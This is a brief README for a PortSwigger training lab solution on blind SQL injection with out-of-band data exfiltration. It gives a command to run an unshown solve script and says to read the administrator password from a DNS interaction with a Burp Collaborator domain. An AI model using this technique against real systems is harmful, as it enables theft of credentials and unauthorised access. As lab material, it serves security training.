# Blind SQL injection with out-of-band data exfiltration

https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration

## Exploit

1. `python portswigger/labs/sqli/blind-out-of-band-data-exfiltration/solve.py <lab-url> <collaborator-domain>` (needs Burp Pro; lab firewall allows only Burp Collaborator)
2. Read the password from the DNS interaction (`<PASSWORD>.<collaborator-domain>`), then log in as `administrator`.
